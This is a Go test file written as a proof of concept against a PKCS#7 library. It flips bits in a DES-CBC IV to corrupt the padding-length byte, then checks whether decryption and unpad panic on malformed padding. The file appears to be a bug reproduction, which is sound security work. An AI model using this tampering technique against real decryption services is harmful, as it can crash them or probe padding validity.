package pkcs7

import (
	"fmt"
	"testing"
)

func cbcMsg(t *testing.T, key []byte, xor byte) *PKCS7 {
	t.Helper()
	old := ContentEncryptionAlgorithm
	defer func() { ContentEncryptionAlgorithm = old }()
	ContentEncryptionAlgorithm = EncryptionAlgorithmDESCBC
	der, err := EncryptUsingPSK(nil, key) // empty plaintext -> exactly one padding block (0x08 x8)
	if err != nil {
		t.Fatal(err)
	}
	p7, err := Parse(der)
	if err != nil {
		t.Fatal(err)
	}
	ed := p7.raw.(encryptedData)
	iv := ed.EncryptedContentInfo.ContentEncryptionAlgorithm.Parameters.Bytes
	if len(iv) != 8 {
		t.Fatalf("unexpected iv len %d", len(iv))
	}
	iv[7] ^= xor // single block: IV is the "previous block", so plaintext last byte changes by xor
	return p7
}

func TestZZPadLengthByteCorruption_PoC(t *testing.T) {
	key := []byte("64BitKey")
	for _, c := range []struct {
		name string
		xor  byte
	}{
		{"padlen 0x08 (valid)", 0x00},
		{"padlen 0x09 (invalid, >blocksize, >len)", 0x01},
		{"padlen 0x00 (invalid)", 0x08},
		{"padlen 0xE8 (>len)", 0xE0},
	} {
		p7 := cbcMsg(t, key, c.xor)
		func() {
			defer func() {
				if r := recover(); r != nil {
					fmt.Printf("%-32s PANIC: %v\n", c.name, r)
				}
			}()
			out, err := p7.DecryptUsingPSK(key)
			fmt.Printf("%-32s err=%v out=%q\n", c.name, err, out)
		}()
	}
}

func TestZZUnpadDirectAES(t *testing.T) {
	defer func() { fmt.Printf("unpad(16B, padlen 0xE0, blocklen 16): recovered=%v\n", recover()) }()
	d := make([]byte, 16)
	d[15] = 0xE0
	unpad(d, 16)
}
